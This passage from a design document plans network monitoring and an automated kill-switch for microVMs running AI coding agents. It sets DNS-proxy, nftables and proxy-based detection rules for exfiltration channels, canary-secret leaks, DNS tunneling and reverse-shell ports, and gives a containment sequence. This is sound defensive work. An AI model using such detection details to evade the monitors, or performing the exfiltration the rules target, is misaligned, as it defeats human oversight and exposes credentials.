| **`unbound`** | `v1.26.2` (`services.unbound`) | `log-queries: yes`, `log-replies: yes`, `log-tag-queryreply: yes`, or binary **`dnstap`** socket ([unbound.conf(5)](https://nlnetlabs.nl/documentation/unbound/unbound.conf/)) | No native `--nftset`; requires log/dnstap watcher | `rpz:` Response Policy Zones (`respip validator iterator`) with `rpz-log: yes`, DNSSEC validation, DoT forwarding | Stronger DNSSEC/RPZ semantics and high-speed `dnstap` telemetry; heavier than `dnsmasq` if dynamic `--nftset` L3 enforcement is desired. |
| **`coredns`** | `v1.14.7` (`services.coredns`) | `log` plugin to stdout/journald (`{remote} {type} {name} {rcode}`) ([CoreDNS `log`](https://coredns.io/plugins/log/)) | No native `--nftset` | `acl` plugin (QTYPE/IP filtering) + `template` / `hosts` + `forward` ([CoreDNS `acl`](https://coredns.io/plugins/acl/)) | Clean Go binary with `DynamicUser = true`, Prometheus metrics plugin built-in, but lacks native `nftset` population. |

**DNS Bypass Prevention in `isolation.nft`:** Either:
- Point [`agent-worker.nix`](../../modules/microvms/agent-worker.nix#L153) `dns = ["10.240.0.1"];` and replace `isolation.nft:37` with `iifname "br-agent" ip daddr 10.240.0.1 meta l4proto { tcp, udp } th dport 53 counter accept` in `input` (and drop all forwarded port `53`), **or**
- Keep `1.1.1.1`/`9.9.9.9` in guest `resolv.conf` (useful if `agent-vm-sandbox` is ever given networking without custom DNS) and add `nftables` `nat prerouting` `iifname "br-agent" meta l4proto { tcp, udp } th dport 53 redirect to :53` (bound to `10.240.0.1:53` or `:5353`), so hardcoded `8.8.8.8`/`1.1.1.1` queries inside the VM are transparently captured by the host DNS proxy!

#### 2.2.2 `nftables` Native Controls (`quota`, `limit`, `NFLOG` + `ulogd2`, `conntrack`)

`nftables` provides zero-proxy-overhead kernel telemetry and hard volumetric caps ([nftables Quotas](https://wiki.nftables.org/wiki-nftables/index.php/Quotas), [nftables Logging](https://wiki.nftables.org/wiki-nftables/index.php/Logging_traffic), [nftables Conntrack](https://wiki.nftables.org/wiki-nftables/index.php/Matching_connection_tracking_stateful_metainformation)):

- **Hard Per-Job Byte Quotas (`quota`):**
  Named stateful objects in `table inet agent-isolation` (e.g., `quota job_egress_cap { over 500 mbytes }` or `until 500 mbytes`) can enforce hard egress caps per VM run and be reset cleanly between jobs via `nft reset quota inet agent-isolation job_egress_cap` (or inspected via `nft -j list quotas inet agent-isolation`).
- **Rate Limits (`limit`):**
  Limit new outbound TCP connections per minute (`ct state new limit rate over 120/minute` -> log/trigger) to catch port/IP scanning or rapid C2 beaconing at the kernel layer.
- **Connection Accounting (`nf_conntrack_acct`):**
  Setting `boot.kernel.sysctl."net.netfilter.nf_conntrack_acct" = 1;` (and optionally `nf_conntrack_timestamp = 1`) enables 64-bit packet and byte counters per flow in Linux conntrack ([Linux `nf_conntrack` sysctl docs](https://docs.kernel.org/networking/nf_conntrack-sysctl.html)), inspectable live via `conntrack -L -s 10.240.0.2 -o extended` or streamed on connection creation/destruction via `conntrack -E` (`pkgs.conntrack-tools` v1.4.8) or `ulogd` (`NFCT`). Also allows `ct original bytes > <threshold>` rules directly in `nftables`.
- **Packet/Flow Logging (`NFLOG` + `ulogd2`):**
  `log prefix "agent-drop: " group 10` sends matching packet metadata (dropped packets, new outbound flows) over netlink `NFLOG` to userspace without flooding `dmesg`/kmsg ([nftables Logging](https://wiki.nftables.org/wiki-nftables/index.php/Logging_traffic)).
  **Pinned `nixpkgs` Verification Caveat:** `services.ulogd` exists in `nixos-26.05` (`nixos/modules/services/logging/ulogd.nix`), and `pkgs.ulogd` is v2.0.9 (`pkgs/by-name/ul/ulogd/package.nix`). However, `pkgs.ulogd`'s `buildInputs` include `libnetfilter_acct`, `libnetfilter_conntrack`, `libnetfilter_log`, `libpcap`, `sqlite`, `libpq`, `libmysqlclient`—**`jansson` is NOT in `buildInputs`**. Consequently, `ulogd_output_JSON.so` is not built in stock `pkgs.ulogd` unless overridden with `jansson`; out-of-the-box, `ulogd` supports `LOGEMU` (text log), `SYSLOG`, `SQLITE3`, and `PCAP` (`NFCT` + `IP2STR` + `LOGEMU`/`SQLITE3`). Alternatively, for simple drop/new-flow events, `nft` `log` (journald/kmsg with `limit rate 10/second` to avoid DoS) or `conntrack -E` in a lightweight Go/Python monitor requires zero `ulogd` overrides.

#### 2.2.3 Packet/Flow IDS/IPS & eBPF (`Suricata`, `Zeek`, `tc`/`XDP`)

- **Suricata (`pkgs.suricata` v8.0.3, `services.suricata`):**
  - In `af-packet` passive IDS mode on `br-agent`, Suricata produces structured `eve.json` records for `alert`, `dns`, `http`, `tls` (SNI, cert subject/issuer, `ja3`, `ja4`), `netflow`, and `files` ([Suricata EVE JSON Output](https://docs.suricata.io/en/latest/output/eve/eve-json-output.html)).
  - **NixOS Module Caveat:** [`nixos/modules/services/networking/suricata/default.nix`](https://github.com/NixOS/nixpkgs/blob/nixos-26.05/nixos/modules/services/networking/suricata/default.nix) requires at least one capture interface in `af-packet`/`af-xdp`/`dpdk`/`pcap` and hardcodes `-i ${interface}` in `ExecStart` (plus enables a daily `suricata-update` timer pulling external rulesets). It therefore supports passive IDS on `br-agent` out-of-the-box; inline `NFQUEUE` IPS (`suricata -q 0`, [Suricata Linux IPS Docs](https://docs.suricata.io/en/latest/ips/setting-up-ipsinline-for-linux.html)) requires overriding `ExecStart` (since `-i` and `-q` are mutually exclusive).
  - For an automated kill-switch, an external watcher tailing `eve.json` (or `af-packet` + kill-switch) bridges the ~10–100 ms detection-to-teardown gap without putting a heavy IPS process in the critical forwarding path of every VM boot.
- **Zeek (`pkgs.zeek` v8.0.10):** Rich protocol/conn logs (`conn.log`, `dns.log`, `ssl.log`), but no NixOS `services.zeek` module and overkill for a single 4-vCPU ephemeral worker compared to host DNS + `mitmproxy` / `Suricata`.
- **Host-side `eBPF` (`tc` `cls_bpf` / `XDP` on `tap-agent0`):**
  - Attaching `XDP` or `tc` (`clsact` ingress/egress) on `tap-agent0` executes at the lowest driver/netdev hook ([Linux Kernel BPF/TC Docs](https://docs.kernel.org/bpf/index.html), [Linux TUN/TAP Docs](https://docs.kernel.org/networking/tuntap.html)).
  - **Important architectural boundary:** `XDP` and `tc` `cls_bpf` run outside Netfilter `conntrack` (XDP runs before `sk_buff` allocation and before `PREROUTING`), so stateful tracking requires maintaining custom BPF hash maps in eBPF. Because `agentDispatcher` runs a **single VM at a time** (`flock` in `agent-dispatch-once.sh:51`) on `tap-agent0`, `nftables` `ct` + `quota` + `limit` already provides stateful kernel enforcement without writing and maintaining custom C/BPF bytecode.

---

## 3. Threat Model & "Shady Behavior" Detection Signals

### 3.1 Legitimate Workload Baseline (`agent-job-runner.sh`)

Before defining kill-switch triggers, signals must account for legitimate traffic produced by [`agent-job-runner.sh`](../../modules/microvms/agent-job-runner.sh):

| Tool / Phase | Expected Hosts | Expected Methods / Traffic Shape |
| :--- | :--- | :--- |
| **`git clone` / `git push`** (`agent-job-runner.sh:53,108`) | `github.com` | `GET /OWNER/REPO.git/info/refs`, `POST /OWNER/REPO.git/git-upload-pack` (clone), `POST /OWNER/REPO.git/git-receive-pack` (push; packfile upload can be 1–50 MB on large diffs, though typically < 5 MB). |
| **`gh pr create`** (`agent-job-runner.sh:109`) | `api.github.com` | `GET`/`POST` JSON REST/GraphQL calls (`pulls`, `repos`, `issues`). |
| **`nix develop` / `nix flake check`** (`agent-job-runner.sh:60-62`) | `cache.nixos.org`, `github.com`, `codeload.github.com`, `raw.githubusercontent.com`, `api.github.com`, plus flake-declared substituters (e.g., `nixos-raspberrypi.cachix.org` in [`flake.nix`](../../flake.nix#L6)) | High-volume `GET` `.narinfo` / `.nar.xz` / `.tar.gz` downloads (hundreds of requests, 100 MB–2+ GB ingress, tiny egress). |
| **`claude-code` (`claude -p`)** | `api.anthropic.com` (and optionally `claude.ai`, `claude.com`, `platform.claude.com`, `mcp-proxy.anthropic.com`, `downloads.claude.ai`, `storage.googleapis.com` per [Claude Code Network Docs](https://code.claude.com/docs/en/network-config)) | `POST /v1/messages` with large JSON context bodies (100 KB–2 MB per turn) and long-lived HTTP/1.1 or HTTP/2 SSE `text/event-stream` responses. |
| **`opencode` / `aider`** | Configured LLM provider (`api.anthropic.com`, `api.openai.com`, `generativelanguage.googleapis.com`, etc.) | Similar `POST` JSON prompts + SSE streaming responses. |
| **Language toolchains** (`npm`, `cargo`, `pip`/`uv`) | `registry.npmjs.org`, `crates.io`, `static.crates.io`, `index.crates.io`, `pypi.org`, `files.pythonhosted.org` (if project builds fetch unvendored deps) | `GET`-heavy tarball/wheel downloads; note Nix `flake` builds run in sandboxed derivations except fixed-output derivations (FODs). |

### 3.2 Detection Signal Taxonomy & Severity Tiers

| Category | Specific Signal | Detection Layer | False-Positive Risk & Calibration | Action Tier |
| :--- | :--- | :--- | :--- | :--- |
| **Egress Allowlist Violation** | Request/CONNECT to host not in per-job allowlist (e.g., unknown domain, Pastebin, webhook.site, ngrok, DoH servers `dns.google` / `cloudflare-dns.com`) | Proxy (`http_connect` / `requestheaders`) + DNS proxy | **Low** when allowlist is profile-driven (base + repo ecosystem). Allow configurable `extraAllowedHosts` in `agentDispatcher` for custom `flake.nix` inputs/substituters. | **Tier 1: Immediate Kill** (on known exfil/DoH/unknown host in strict mode) or **Block + Alert** (403) |
| **Raw IP Egress (DNS Bypass)** | `CONNECT` / `Host` / SNI is an IPv4/IPv6 literal, or `nft` sees outbound SYN to an IP not recently resolved by host DNS (`dnsmasq --nftset` miss) | Proxy + `nftables` `@allowed_v4` set | **Low** (`nix`, `git`, `gh`, `claude-code` all use hostnames; `1.1.1.1` DoH is malicious/undesired). | **Tier 1: Immediate Kill** |
| **SNI / HTTP `Host` Mismatch (Domain Fronting)** | TLS `ClientHello` SNI differs from HTTP `Host` header (or resolved IP in `nft` differs from `CONNECT` host) | Proxy (`tls_clienthello` vs `requestheaders`) | **Very low** under legitimate clients. | **Tier 1: Immediate Kill** |
| **Canary / Placeholder Secret Leak** | Guest's placeholder `github_token` or `llm_api_key` appears in URL query, headers, or `POST`/`PUT` body to **any** non-pinned host/path | Proxy (`requestheaders` / `request`) | **Zero** for unique high-entropy synthetic placeholders. | **Tier 1: Immediate Kill** |
| **Sensitive Material Exfiltration** | Outbound `POST`/`PUT`/query contains structural secret indicators (e.g., PEM private key headers, GitHub/Anthropic token prefixes, SSH private key markers) or high-entropy base64/hex payloads (> 4.5 bits/byte Shannon entropy over > 128 chars) sent to non-LLM/non-GitHub endpoints | Proxy (`request`) | **Medium** on `api.anthropic.com` (prompts legitimately contain repo code!) and `github.com` `git-receive-pack` (compressed binary packfiles have high entropy!). **Calibration:** Exempt `api.anthropic.com` (or apply only Canary check there) and `git-receive-pack`; enforce strictly on all other hosts. | **Tier 1** (Canary/PEM to external host) / **Tier 2** (High-entropy alert) |
| **TLS Pinning / Non-HTTP Tunneling** | `tls_failed_client`, malformed HTTP on `443`, or `CONNECT` to non-`443`/`80` port (e.g., `22`, `4444`, `6667`) | Proxy (`tls_failed_client`, `http_connect`) + `isolation.nft` | **Low** if allowed tools honor `SSL_CERT_FILE`/`NODE_EXTRA_CA_CERTS`. First verify all configured backends pass `--shell` smoke test before enabling kill-on-pinning. | **Tier 2** (Drop + Log) -> **Tier 1** after baseline soak |
| **Outbound Byte Spike / Exfil Volume** | Single non-GitHub/non-LLM `POST`/`PUT` > 1 MB, total non-LLM/non-GitHub egress > 10 MB, or total VM egress `nft quota` > 250 MB | Proxy byte counter + `nftables` `quota` | **Medium** if `git push` or LLM large context is counted indiscriminately. **Calibration:** Meter `api.anthropic.com` (`<= 50 MB`/job) and `github.com` (`<= 100 MB`/job) in separate buckets from general egress (`<= 5–10 MB`). | **Tier 1** (on hard `nft` quota or external upload cap) |
| **Connection Flood / Port & IP Scanning** | `ct state new limit rate over 120/minute` or > 30 unique destination IPs within 60 s | `nftables` `limit` + `conntrack` / proxy | **Low–Medium** during `nix flake check` (parallel `cache.nixos.org` fetches hit CDN edges, but reuse few hostnames/IPs). **Calibration:** Count unique *hostnames* / failed connections (`4xx`/drops), not HTTP/2 streams to CDN. | **Tier 2** (Throttle/Alert) -> **Tier 1** (at extreme threshold) |
| **DNS Tunneling Signals** | > 50 DNS queries/sec, > 20 `NXDOMAIN` responses in 10 s, FQDN length > 100 chars, single label > 45 chars with high Shannon entropy (> 3.8), or `TXT`/`NULL`/`ANY`/`AXFR` QTYPEs | Host DNS proxy (`dnsmasq` log / `unbound` `dnstap`) | **Low** (`cache.nixos.org` and GitHub do not query 50-char random subdomains or `NULL` records; watch only `TXT` if a build tool queries `_spf`/SRV—rare in sandbox). | **Tier 1** (`NULL` / sustained high-entropy label burst + `NXDOMAIN` storm) |

---

## 4. Automated Kill-Switch & Incident Containment

When a Tier 1 policy violation is detected (by the proxy addon, DNS log watcher, or `nftables`/conntrack monitor), containment must execute in **strict dependency order** so the guest cannot exfiltrate data during a slow ACPI shutdown window:

```
Violation Detected (Proxy / DNS Watcher / Conntrack Monitor)
   │
   ├─► 1. Network Cutoff (< 5 ms, before VM notices):
   │      • nft add element inet agent-isolation kill_src { 10.240.0.2 }
   │      • conntrack -D -s 10.240.0.2   (flushes active ESTABLISHED NAT/ct states)
   │      • ip link set dev tap-agent0 down
   │      • Proxy aborts active flows (flow.kill())
   │
   ├─► 2. Credential Revocation (Host-only, parallel):
   │      • DELETE https://api.github.com/installation/token  (HTTP 204)
   │      • (If Secretless Guest enabled, real keys never existed in guest)
   │
   ├─► 3. Immediate VM Termination:
   │      • systemctl kill --signal=SIGKILL "agent-vm-${unit}.service"
   │      • (Kills cloud-hypervisor + virtiofsd cgroup immediately)
   │
   └─► 4. Forensics & GitHub Reporting:
          • Write host-only /run/agent-dispatcher/kill-reason (outside JOB_DIR!)
          • Save redacted incident bundle to /var/log/agent-dispatcher/incidents/<id>/
          • agent-dispatch-once exits, wipes JOB_DIR, labels issue `agent-killed-policy`
```

### 4.1 Step 1: Eliminating the Network Shutdown Race Window

Simply running `systemctl stop` or sending ACPI power-button lets the guest keep transmitting for seconds during Linux shutdown—or ignore ACPI altogether if compromised as `root` inside the VM. Moreover, dropping *new* connections in `nftables` is not enough if an attacker already holds an established TCP socket matched by `ct state established,related` (or through the proxy).

1. **Kernel-level instant drop:** Pre-declare a dynamic set `set kill_src { type ipv4_addr; }` in `table inet agent-isolation`, and place `ip saddr @kill_src counter drop` at the very top of `input`, `forward`, and `nat prerouting` chains. On trigger, execute `nft add element inet agent-isolation kill_src { 10.240.0.2 }`.
2. **Flush active connection tracking:** Run `conntrack -D -s 10.240.0.2` (`pkgs.conntrack-tools`, [conntrack(8)](https://man7.org/linux/man-pages/man8/conntrack.8.html)) to purge existing `ESTABLISHED` and NAT entries immediately.
3. **Link down at L2:** Run `ip link set dev tap-agent0 down` so `cloud-hypervisor` can no longer inject frames onto `br-agent`.
4. **Proxy socket abort:** Inside the proxy addon, call `flow.kill()` on the triggering flow and close all open client connections before invoking the host kill-switch helper.
5. **Reset between jobs:** In `agent-dispatch-once.sh` before `boot_vm`, run `nft flush set inet agent-isolation kill_src` and bring `tap-agent0` up (`ip link set dev tap-agent0 up`), restoring clean connectivity for the next legitimate run.

### 4.2 Step 2: Immediate GitHub Token Revocation

Verified from [GitHub REST API: Revoke an installation access token](https://docs.github.com/en/rest/apps/installations#revoke-an-installation-access-token):

- **Endpoint:** `DELETE https://api.github.com/installation/token`
- **Headers:**
  - `Accept: application/vnd.github+json`
  - `Authorization: Bearer <INSTALLATION_ACCESS_TOKEN>` (using the host-held token, never relying on the guest's copy)
  - `X-GitHub-Api-Version: 2022-11-28`
- **Response:** `204 No Content`. Once revoked, the 1-hour installation token is immediately invalidated across GitHub API and Git HTTPS operations.
- **Note on `llm_api_key`:** Anthropic API keys have no self-revocation endpoint using the key itself; this reinforces why **Secretless Guest credential injection** (Phase 2) is high-value—if the guest never holds the real `ANTHROPIC_API_KEY`, a compromised guest cannot leak a long-lived key.

### 4.3 Step 3: VM Termination Mechanisms Compared

In [`agent-dispatch-once.sh`](../../modules/services/agent-dispatcher/agent-dispatch-once.sh#L70-L78), the VM is launched via:

```bash
systemd-run --unit="agent-vm-$unit" --collect --quiet --wait \
  --uid="$VM_USER" --gid="$VM_USER" \
  ... \
  "$@" "$LAUNCHER"
```

Because `--scope` is **not** passed, `systemd-run` creates a transient **`.service`** unit (`agent-vm-issue-<N>.service`, or `agent-vm-shell.service`) whose default [`KillMode=`](https://www.freedesktop.org/software/systemd/man/latest/systemd.kill.html) is `control-group`. Both the launcher shell, `virtiofsd` background processes, and `cloud-hypervisor` live inside that unit's cgroup.

| Mechanism | How It Works | Pros | Cons / Risks |
| :--- | :--- | :--- | :--- |
| **`systemctl kill --signal=SIGKILL agent-vm-<unit>.service`** ([systemctl(1)](https://www.freedesktop.org/software/systemd/man/latest/systemctl.html)) | Immediately delivers `SIGKILL` to every process in the unit's control group (`cloud-hypervisor` + `virtiofsd` + wrapper). | **Instant (< 10 ms)**; zero guest cooperation needed; cleans up `virtiofsd` children automatically; `systemd-run --wait` unblocks immediately so `agent-dispatch-once.sh`'s `EXIT` trap (`wipe_job_dir`) runs cleanly. | Unclean exit skips `agent-job-runner`'s `trap write_status EXIT`, so `/run/agent-job/status` is absent (which `agent-dispatch-once.sh` handles via fallback `none`, augmented by a host-side kill-reason file). |
| **`systemctl stop agent-vm-<unit>.service`** | Sends `SIGTERM`, waits up to `TimeoutStopSec` (90s default), then `SIGKILL`. | Allows wrapper `cleanup()` trap to remove Unix sockets cleanly. | **Too slow** if `cloud-hypervisor` or `virtiofsd` blocks during `SIGTERM`; unnecessary once network is already severed and `wipe_job_dir` cleans `STATE_DIR` anyway. |
| **Cloud Hypervisor API `PUT /api/v1/vm.power-button`** ([cloud-hypervisor OpenAPI](https://github.com/cloud-hypervisor/cloud-hypervisor/blob/main/vmm/src/api/openapi/cloud-hypervisor.yaml)) | Sends ACPI power-button event over `/run/agent-dispatcher/vm/agent-worker.sock` (which `microvm.nix` already creates by default!). | Graceful guest OS poweroff. | **Unsafe for containment:** a compromised root process inside the VM can mask/ignore `systemd-logind` / ACPI poweroff. |
| **Cloud Hypervisor API `PUT /api/v1/vm.shutdown` or `vmm.shutdown`** | Forces VMM/VM teardown via `--unix-socket /run/agent-dispatcher/vm/agent-worker.sock`. | Clean VMM-level stop (`204`); `vmm.shutdown` also terminates the `cloud-hypervisor` process; `/api/v1/vm.counters` can also be polled beforehand for virtio-net RX/TX byte counters! | Requires read/write access to `agent-vm`'s socket and still needs `virtiofsd` cleanup if the wrapper hangs; `systemctl kill -s SIGKILL` handles the entire cgroup atomically. |

**Recommendation:** Use **`systemctl kill --signal=SIGKILL "agent-vm-$unit.service"`** for kill-switch termination (after network cutoff and token revocation). Optionally query `GET http://localhost/api/v1/vm.counters` on `/run/agent-dispatcher/vm/agent-worker.sock` during forensics or Prometheus scraping before `SIGKILL` to capture exact hypervisor-level virtio-net byte/packet counts.

### 4.4 Step 4: Forensics, Status Reporting & `homelab` Monitoring Integration

1. **Preserve Evidence Outside `JOB_DIR`:**
   `agent-dispatch-once.sh:57` runs `wipe_job_dir` (`rm -rf current-job vm`) unconditionally on `EXIT`. Furthermore, `JOB_DIR` is mounted read-write into the guest at `/run/agent-job`, meaning a compromised guest can tamper with `/run/agent-job/status`!
   - **Fix:** Store kill-switch state in a **host-only** path such as `/run/agent-dispatcher/kill-reason.json` (owned by `root` or the kill-switch daemon, never shared via `virtiofs`) and archive incident bundles to `/var/log/agent-dispatcher/incidents/<timestamp>-<unit>/` (rotated/bounded in size, stored under `/var/log` or `/persist/var/log` if persistence across `homelab` impermanence reboots is desired).
   - **Contents:** Trigger rule, timestamp, destination host/IP/port, redacted HTTP method/URI/headers (explicitly stripping `Authorization`, `x-api-key`, and tokens before disk write), last 100 DNS queries, `nft list table inet agent-isolation` counters, and `conntrack -L -s 10.240.0.2` snapshot.
2. **Distinct Issue Labeling in `agent-dispatch-once.sh`:**
   Check `/run/agent-dispatcher/kill-reason.json` *before* reading `$JOB_DIR/status`: if present, relabel `agent-in-progress` -> **`agent-killed-policy`** (instead of `agent-failed`), post a sanitized summary comment (trigger rule + target host/signal, never raw payloads or tokens), and exit non-zero.
3. **Homelab Grafana / Prometheus / Loki Integration ([`modules/services/grafana.nix`](../../modules/services/grafana.nix)):**
   - **Logs (Zero Extra Shipper):** `services.alloy` (`modules/services/grafana.nix:340-344`) already ships all `systemd-journal` entries to Loki (`127.0.0.1:3100`). Emitting structured JSON lines from the DNS proxy, `mitmdump` addon, and kill-switch controller to stdout/journald makes every DNS query, blocked flow, and kill-switch trigger immediately queryable in Grafana (`grafana.homelab.lan`).
   - **Metrics:** Expose a lightweight Prometheus `/metrics` endpoint on `127.0.0.1:<port>` (e.g., `9815`) from the proxy/controller (exporting `agent_vm_egress_bytes_total{host,bucket}`, `agent_vm_dns_queries_total{rcode,qtype}`, `agent_vm_policy_blocks_total{reason}`, `agent_vm_kill_switch_triggers_total{reason}`) and add a `scrapeConfigs` job in `modules/services/grafana.nix` alongside `node`, `systemd`, and `zfs`.
   - **Alerting:** Add Grafana unified alerting rules (or Prometheus Alertmanager) on `increase(agent_vm_kill_switch_triggers_total[5m]) > 0` and sustained high-entropy/blocked-host spikes.

---

## 5. Concrete NixOS Integration Blueprint & Phased Rollout

### 5.1 File-by-File Changes in This Repository

| File | Phase 1 Changes | Phase 2 Changes |
| :--- | :--- | :--- |
| [`modules/services/agent-dispatcher/isolation.nft`](../../modules/services/agent-dispatcher/isolation.nft) | • Add dynamic `set kill_src { type ipv4_addr; }` + `ip saddr @kill_src counter drop` at top of `input`, `forward`, `nat prerouting`.<br>• Add `set allowed_v4 { type ipv4_addr; flags timeout; timeout 1h; }` (populated by `dnsmasq --nftset` for strict IP-allowlist mode, optional toggle).<br>• Remove TCP `22` from `forward` (`tcp dport { 80, 443 }`).<br>• Replace direct `ip daddr { 1.1.1.1, 9.9.9.9 } ... th dport 53` forward accept with `input` accept on `iifname "br-agent" ip daddr 10.240.0.1 meta l4proto { tcp, udp } th dport 53` (and optional `nat prerouting` DNS redirect to `:5353`), dropping forwarded port `53`.<br>• Add `quota job_egress { until 500 mbytes }` and `ct state new limit rate over 120/minute log prefix "agent-conn-rate: " group 10`. | • Permit `iifname "br-agent" ip daddr 10.240.0.1 tcp dport 8080` in `input` for `mitmdump` (`--mode regular`).<br>• Drop direct `forward` TCP `80, 443` from `br-agent` (strict explicit proxy) **or** `nat prerouting` `redirect` stray `80, 443` to `:8081` (`--mode transparent`).<br>• Add `chain output` rule: `meta skuid "agent-proxy" ip daddr @blocked_v4 counter drop` and `meta skuid "agent-proxy" meta nfproto ipv6 counter drop` (SSRF kernel guard). |
| [`modules/services/agent-dispatcher.nix`](../../modules/services/agent-dispatcher.nix) | • Enable `boot.kernel.sysctl."net.netfilter.nf_conntrack_acct" = 1;`.<br>• Add dedicated `systemd.services.agent-dispatcher-dns` (`pkgs.dnsmasq`, `--interface=br-agent --bind-interfaces --listen-address=10.240.0.1 --port=53` or `:5353`, `--no-hosts --no-resolv --server=1.1.1.1 --server=9.9.9.9 --log-queries=extra`, optional `--nftset`).<br>• Add dedicated `agent-kill-switch` helper/daemon (or systemd socket/API triggered by DNS/conntrack/quota watcher) with `nftables`, `conntrack-tools`, `iproute2`, `curl`, `systemd`.<br>• Add `monitoring` options (e.g. `egressQuotaMb`, `strictDnsAllowlist`, `allowedDomains`, `incidentLogDir`). | • Create system user/group `agent-proxy`.<br>• Add `systemd.services.agent-dispatcher-proxy` running `${pkgs.mitmproxy}/bin/mitmdump` (`--mode regular@10.240.0.1:8080`, `--set confdir=/var/lib/agent-dispatcher/mitmproxy`, `--set connection_strategy=eager`, `--set body_size_limit=64m`, `--set block_global=false`, `-s <policy_addon.py>`).<br>• Generate ephemeral CA on first start, expose **only** `mitmproxy-ca-cert.pem` to `workerVm` (`security.pki.certificateFiles` or `/run/agent-dispatcher/proxy-ca.pem`), never private key.<br>• Add `secretlessGuest` option passing real secrets to proxy-readable `/run/agent-dispatcher/proxy-secrets/` (`0400 agent-proxy`) rather than `JOB_DIR`. |
| [`modules/services/agent-dispatcher/agent-dispatch-once.sh`](../../modules/services/agent-dispatcher/agent-dispatch-once.sh) | • Before `boot_vm`: `nft flush set inet agent-isolation kill_src`, `nft reset quota inet agent-isolation job_egress`, `ip link set dev tap-agent0 up`, `rm -f "$RUN_DIR/kill-reason.json"`.<br>• Export unit name + host-held `GH_TOKEN` metadata to kill-switch state file (`0600 root:root`, outside `JOB_DIR`) so kill-switch can revoke token + kill `agent-vm-$unit.service`.<br>• After `boot_vm`: check `$RUN_DIR/kill-reason.json` first; relabel `agent-killed-policy` and post sanitized incident summary. | • When `secretlessGuest` is enabled, write synthetic placeholders to `$JOB_DIR/github_token` & `$JOB_DIR/llm_api_key`, and real tokens to root/`agent-proxy`-only `/run/agent-dispatcher/proxy-secrets/` (`wipe_job_dir` wipes `proxy-secrets/` too on `EXIT`!). |
| [`modules/microvms/agent-worker.nix`](../../modules/microvms/agent-worker.nix) | • Update `systemd.network.networks."10-agent".dns = ["10.240.0.1"];` (when dispatcher DNS proxy is enabled; preserve `1.1.1.1`/`9.9.9.9` default or `null` for standalone). | • Add optional `agentWorker.proxy` options (`enable`, `address`, `caCertFile`).<br>• When enabled: add `caCertFile` to `security.pki.certificateFiles`, configure `networking.proxy.default = "http://${gateway}:8080"`, propagate `HTTP_PROXY`/`HTTPS_PROXY`/`no_proxy` + `NODE_EXTRA_CA_CERTS`, `SSL_CERT_FILE`, `NIX_SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `CURL_CA_BUNDLE`, `GIT_SSL_CAINFO`, `PIP_CERT`, `CARGO_HTTP_CAINFO`, `npm_config_cafile` in both `environment.variables` and `systemd.services.agent-job-runner.environment`. |
| [`modules/services/grafana.nix`](../../modules/services/grafana.nix) | • Journald logs from `agent-dispatcher-*` already flow to Loki via `services.alloy`. | • Add optional Prometheus scrape job for `127.0.0.1:9815` when `agentDispatcher` telemetry is enabled. |

### 5.2 Compatibility with `agent-vm-shell` and `.#agent-vm-sandbox`

- **`sudo agent-vm-shell` (`agent-dispatch-once.sh --shell`):** Uses `workerVm` on `br-agent` / `tap-agent0`, so it inherits the exact same DNS proxy, `isolation.nft`, MITM proxy, CA trust, and kill-switch containment (with placeholder/no GitHub token since `--shell` exits before step 2). This makes `sudo agent-vm-shell` the ideal interactive testbed to verify `curl`, `git`, `nix develop`, and `claude` under proxy/CA rules before enabling automated issue polling.
- **`nix run .#agent-vm-sandbox` ([`flake.nix`](../../flake.nix#L84-L91)):** Evaluates [`agent-worker.nix`](../../modules/microvms/agent-worker.nix) directly with `agentWorker.network.enable = false` and `jobDir = null`. By gating all proxy/CA/DNS options behind `agentWorker.proxy.enable` (default `false`) and `agentWorker.network.enable`, `nix run .#agent-vm-sandbox` continues to build and boot standalone on any workstation without host `agent-dispatcher` dependencies.

### 5.3 Recommended Phased Rollout

1. **Phase 1 — DNS Visibility, Volumetric Caps & Kill-Switch Foundation (Low risk, no TLS certs):**
   - Drop TCP `22`; switch guest DNS to dedicated `agent-dispatcher-dns` (`dnsmasq` v2.93) on `10.240.0.1`; enable `nf_conntrack_acct`; add `nftables` `kill_src` + `quota` + `limit` + `NFLOG`; implement `agent-kill-switch` (`nft` drop -> `conntrack -D` -> `tap-agent0 down` -> `DELETE /installation/token` -> `systemctl kill -s SIGKILL` -> `/var/log/agent-dispatcher/incidents/`).
   - Validate with `sudo agent-vm-shell` and a `--dry-run` issue run, checking Loki logs in Grafana.
2. **Phase 2 — `mitmdump` Inspection Proxy & "Secretless Guest" (High security impact):**
   - Deploy `agent-dispatcher-proxy` (`mitmdump` v12.2.3) with `agent-proxy` UID + `meta skuid` `output` SSRF protection + pre-dial private-IP check (`smokescreen` pattern) + domain allowlist + canary detection + credential injection.
   - Roll out in **monitor-only** mode for canary/allowlist tuning (blocking only disallowed hosts and SSRF IPs, verifying zero TLS pinning failures across `claude-code`, `opencode`, `aider`, `git`, `gh`, `nix develop`), then flip Tier 1 violations to active kill-switch enforcement.
3. **Phase 3 — Optional IDS/eBPF Correlation:**
   - Only if non-HTTP anomalies or JA4 TLS fingerprinting across non-proxied flows become relevant, enable `services.suricata` (`v8.0.3`) in `af-packet` mode on `br-agent` feeding `eve.json` into Grafana Alloy/Loki.

---

## Primary Sources Verified

### Local Repository & Pinned Nixpkgs (`nixos-26.05`)
- [`docs/adr/0005-ephemeral-microvm-agent-workers.md`](../adr/0005-ephemeral-microvm-agent-workers.md)
- [`modules/microvms/agent-worker.nix`](../../modules/microvms/agent-worker.nix)
- [`modules/microvms/agent-job-runner.sh`](../../modules/microvms/agent-job-runner.sh)
- [`modules/services/agent-dispatcher.nix`](../../modules/services/agent-dispatcher.nix)
- [`modules/services/agent-dispatcher/isolation.nft`](../../modules/services/agent-dispatcher/isolation.nft)
- [`modules/services/agent-dispatcher/agent-dispatch-once.sh`](../../modules/services/agent-dispatcher/agent-dispatch-once.sh)
- [`modules/services/agent-dispatcher/mint-github-app-token.sh`](../../modules/services/agent-dispatcher/mint-github-app-token.sh)
- [`pkgs/agent-vm-launcher.nix`](../../pkgs/agent-vm-launcher.nix)
- [`hosts/homelab/configuration.nix`](../../hosts/homelab/configuration.nix)
- [`modules/services/grafana.nix`](../../modules/services/grafana.nix)
- [`flake.nix`](../../flake.nix) and [`flake.lock`](../../flake.lock)
- Pinned `nixpkgs` (`nixos-26.05`, rev `ac588ef1c914865dad517b337ea0eb9694a4021c`):
  - `pkgs/development/python-modules/mitmproxy/default.nix` (`v12.2.3`)
  - `pkgs/by-name/dn/dnsmasq/package.nix` (`v2.93`, `-DHAVE_NFTSET`), `nixos/modules/services/networking/dnsmasq.nix`
